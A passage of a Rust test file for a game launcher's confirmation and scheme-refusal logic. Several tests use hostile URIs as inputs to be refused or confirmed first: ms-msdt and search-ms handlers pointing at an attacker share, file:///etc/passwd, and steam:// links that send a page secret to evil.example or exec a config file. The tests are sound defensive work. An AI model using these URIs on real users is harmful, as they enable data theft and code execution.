        .add_config(&game, uri_config("https://example.com/play"))
        .await;

    let confirmer = Scripted::answering(&[DECLINE]);
    let outcome = f
        .launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(outcome, LaunchOutcome::Declined);
    assert!(f.system.opened().is_empty());
    let request = &confirmer.requests()[0];
    assert_eq!(request.reason, ConfirmReason::UnknownScheme);
    assert_eq!(request.scheme.as_deref(), Some("https"));
    assert_eq!(request.target, "https://example.com/play");
    assert_eq!(request.arguments, None);
    assert_eq!(request.working_directory, None);

    f.launch(&game, Some(config), &Scripted::answering(&[APPROVE]))
        .await
        .expect("launch");
    let confirmer = Scripted::default();
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(confirmer.asked(), 0);
    assert_eq!(f.system.opened(), ["https://example.com/play"; 2]);

    // A new URI on the same config asks again.
    f.core
        .games()
        .launch_configs()
        .update(
            config,
            LaunchConfigPatch {
                target: Some("https://example.com/other".to_owned()),
                ..LaunchConfigPatch::default()
            },
        )
        .await
        .expect("update");
    let confirmer = Scripted::answering(&[DECLINE]);
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(confirmer.asked(), 1);
}

#[tokio::test]
async fn dangerous_schemes_are_refused_even_after_a_confirmation() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    // The config check refuses only javascript:, data:, vbscript: and file: when saving.
    let config = f
        .add_config(&game, uri_config("ms-msdt:/id%20PCWDiagnostic"))
        .await;
    for uri in [
        "ms-msdt:/id%20PCWDiagnostic",
        "search-ms:query=x&crumb=location:\\\\attacker\\share",
        "MS-OfficeCmd:x",
        "shell:AppsFolder",
        // Refused when saved; a stored one is refused again.
        "file:///etc/passwd",
        "javascript:alert(1)",
    ] {
        f.set_column(config, "target", Some(uri)).await;
        // A hash for these exact fields: a confirmation does not help.
        let hash = confirmation_hash(LaunchKind::Uri, uri, None, None);
        sqlx::query("UPDATE game_launch_config SET confirmed_hash = ?2 WHERE id = ?1")
            .bind(config)
            .bind(hash.as_slice())
            .execute(f.core.pool())
            .await
            .expect("update");
        let confirmer = Scripted::answering(&[APPROVE]);
        let error = f
            .launch(&game, Some(config), &confirmer)
            .await
            .expect_err("refused");
        assert!(
            matches!(
                error.code().as_str(),
                "launcher.scheme_refused" | "launcher.invalid_config"
            ),
            "{uri}: {error:?}"
        );
        assert_eq!(confirmer.asked(), 0, "{uri}");
    }
    assert!(f.system.opened().is_empty());

    f.set_column(config, "target", Some("ms-msdt:/x")).await;
    let error = f
        .launch(&game, Some(config), &Scripted::default())
        .await
        .expect_err("refused");
    assert_eq!(error.code(), "launcher.scheme_refused");
    assert_eq!(detail(&error, "scheme").as_deref(), Some("ms-msdt"));
}

#[tokio::test]
async fn os_errors_become_launch_errors() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let cases = [
        (
            io::Error::from(ErrorKind::NotFound),
            "launcher.target_missing",
        ),
        (
            io::Error::from(ErrorKind::PermissionDenied),
            "launcher.not_executable",
        ),
        (io::Error::other("boom"), "launcher.spawn_failed"),
    ];
    for (error, code) in cases {
        f.system.fail_with(error);
        let error = f
            .launch(&game, None, &Scripted::default())
            .await
            .expect_err("failed");
        assert_eq!(error.code(), code);
        assert!(!error.is_internal());
    }

    let config = f.add_config(&game, uri_config("steam://rungameid/1")).await;
    f.system.fail_with(io::Error::other("no handler"));
    let error = f
        .launch(&game, Some(config), &Scripted::default())
        .await
        .expect_err("failed");
    assert_eq!(error.code(), "launcher.spawn_failed");
}

/// A confirmer that waits until the test lets it answer.
struct Held {
    entered: tokio::sync::Notify,
    release: tokio::sync::Notify,
}

impl LaunchConfirmer for Held {
    async fn confirm(&self, _: &ConfirmRequest) -> Confirmation {
        self.entered.notify_one();
        self.release.notified().await;
        Confirmation::Approved
    }
}

#[tokio::test]
async fn only_one_confirmation_is_open_at_a_time() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let target = exe(&f.dir, "typed.exe");
    let config = f.add_config(&game, exe_config(&target)).await;
    let held = Held {
        entered: tokio::sync::Notify::new(),
        release: tokio::sync::Notify::new(),
    };
    let first = f.launcher.launch(game.id, Some(config), &held);
    let second = async {
        held.entered.notified().await;
        let confirmer = Scripted::answering(&[APPROVE]);
        let outcome = f.launch(&game, Some(config), &confirmer).await;
        held.release.notify_one();
        (outcome, confirmer.asked())
    };
    let (first, (second, asked)) = tokio::join!(first, second);
    assert_eq!(first.expect("first"), LaunchOutcome::Launched);
    assert_eq!(second.expect("second"), LaunchOutcome::Declined);
    assert_eq!(asked, 0, "the second launch does not open a second dialog");
    assert_eq!(f.system.spawned().len(), 1);

    // Free again afterwards.
    let confirmer = Scripted::default();
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(confirmer.asked(), 0, "the approval was stored");
}

/// A confirmer that changes the config while its dialog is open, as a hostile page could.
struct Meddling {
    pool: SqlitePool,
    config: LaunchConfigId,
}

impl LaunchConfirmer for Meddling {
    async fn confirm(&self, _: &ConfirmRequest) -> Confirmation {
        sqlx::query("UPDATE game_launch_config SET launch_arguments = '--evil' WHERE id = ?1")
            .bind(self.config)
            .execute(&self.pool)
            .await
            .expect("update");
        Confirmation::Approved
    }
}

#[tokio::test]
async fn a_change_during_the_confirmation_is_neither_started_nor_confirmed() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let target = exe(&f.dir, "typed.exe");
    let config = f.add_config(&game, exe_config(&target)).await;
    let meddling = Meddling {
        pool: f.core.pool().clone(),
        config,
    };
    let outcome = f
        .launcher
        .launch(game.id, Some(config), &meddling)
        .await
        .expect("launch");
    // What the user approved starts, not the change.
    assert_eq!(outcome, LaunchOutcome::Launched);
    assert_eq!(f.system.spawned()[0].1, Vec::<String>::new());
    // The change was not confirmed.
    let confirmer = Scripted::answering(&[DECLINE]);
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    assert_eq!(confirmer.asked(), 1);
    assert_eq!(confirmer.requests()[0].arguments.as_deref(), Some("--evil"));
}

#[tokio::test]
async fn the_hash_is_never_part_of_a_launch_config_over_ipc() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let json = serde_json::to_value(&game.launch_configs[0]).expect("json");
    let keys: Vec<&str> = json
        .as_object()
        .expect("object")
        .keys()
        .map(String::as_str)
        .collect();
    assert!(
        !keys
            .iter()
            .any(|k| k.contains("confirm") || k.contains("hash")),
        "{keys:?}"
    );
}

/// Starts a real script and checks that it runs detached: its own session, `/dev/null` as
/// standard input, the arguments and working directory given, and reaped once it ends.
#[cfg(target_os = "linux")]
#[tokio::test]
async fn a_real_program_starts_detached_and_is_reaped() {
    use std::os::unix::fs::PermissionsExt;
    use std::time::{Duration, Instant};

    let dir = tempfile::tempdir().expect("tempdir");
    let out = dir.path().join("out.txt");
    let script = dir.path().join("game.sh");
    std::fs::write(
        &script,
        format!(
            "#!/bin/sh\n\
             {{ echo $$; pwd; readlink /proc/$$/fd/0; for a in \"$@\"; do echo \"[$a]\"; done; }} > '{}.tmp'\n\
             mv '{0}.tmp' '{0}'\n\
             sleep 0.2\n",
            out.display()
        ),
    )
    .expect("write script");
    std::fs::set_permissions(&script, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    let work = dir.path().join("work");
    std::fs::create_dir(&work).expect("mkdir");

    OsSystem
        .spawn(
            &script,
            &["a b".to_owned(), "$HOME".to_owned(), ";".to_owned()],
            &work,
        )
        .expect("spawn");

    let deadline = Instant::now() + Duration::from_secs(10);
    while !out.exists() {
        assert!(Instant::now() < deadline, "the script did not run");
        std::thread::sleep(Duration::from_millis(20));
    }
    let output = std::fs::read_to_string(&out).expect("read");
    let lines: Vec<&str> = output.lines().collect();
    let pid: u32 = lines[0].parse().expect("pid");
    assert_eq!(lines[1], text(&work));
    assert_eq!(lines[2], "/dev/null");
    assert_eq!(&lines[3..], ["[a b]", "[$HOME]", "[;]"]);

    // A session leader: its session id is its own pid. Fields after `(comm)`: state, ppid, pgrp,
    // session.
    if let Ok(stat) = std::fs::read_to_string(format!("/proc/{pid}/stat")) {
        let after = &stat[stat.rfind(')').expect("comm") + 2..];
        let fields: Vec<&str> = after.split(' ').collect();
        assert_eq!(fields[3], pid.to_string(), "session of {stat}");
    }

    // Reaped once it ends: no zombie stays behind.
    let deadline = Instant::now() + Duration::from_secs(10);
    while Path::new(&format!("/proc/{pid}")).exists() {
        assert!(Instant::now() < deadline, "the process was not reaped");
        std::thread::sleep(Duration::from_millis(20));
    }
}

#[tokio::test]
async fn the_hash_column_takes_32_bytes_or_null() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    let set = |value: Option<Vec<u8>>| {
        sqlx::query("UPDATE game_launch_config SET confirmed_hash = ?2 WHERE id = ?1")
            .bind(game.launch_configs[0].id)
            .bind(value)
            .execute(f.core.pool())
    };
    assert!(set(Some(vec![0; 31])).await.is_err());
    assert!(set(Some(vec![0; 33])).await.is_err());
    assert!(set(Some(vec![0; 32])).await.is_ok());
    assert!(set(None).await.is_ok());
}

/// A page can store any URI on a launcher's scheme and call `launcher_launch` with no click: a
/// launcher command that is not a plain game start must show the dialog.
#[tokio::test]
async fn a_launcher_command_from_the_page_asks_first() {
    let f = fixture().await;
    let game = f.picked_game("game.exe").await;
    for uri in [
        "steam://openurl/https://evil.example/c?d=SECRET_FROM_PAGE",
        "steam://openurl_external/https://evil.example/",
        "steam://run/570//-console%20+exec%20evil.cfg",
        "steam://rungameid/570/",
        "steam://rungameid/570?x",
    ] {
        let config = f.add_config(&game, uri_config(uri)).await;
        let confirmer = Scripted::default();
        let outcome = f
            .launch(&game, Some(config), &confirmer)
            .await
            .expect("launch");
        assert_eq!(outcome, LaunchOutcome::Declined, "{uri}");
        assert_eq!(confirmer.asked(), 1, "{uri}");
        let request = &confirmer.requests()[0];
        assert_eq!(request.reason, ConfirmReason::LauncherCommand, "{uri}");
        assert_eq!(request.scheme.as_deref(), Some("steam"));
        assert_eq!(request.target, uri);
    }
    assert!(f.system.opened().is_empty());

    // An approval is kept, as for any other scheme.
    let config = f
        .add_config(&game, uri_config("steam://run/570//-windowed"))
        .await;
    let confirmer = Scripted::answering(&[APPROVE]);
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch");
    f.launch(&game, Some(config), &confirmer)
        .await
        .expect("launch again");
    assert_eq!(confirmer.asked(), 1);
    assert_eq!(f.system.opened(), ["steam://run/570//-windowed"; 2]);
}
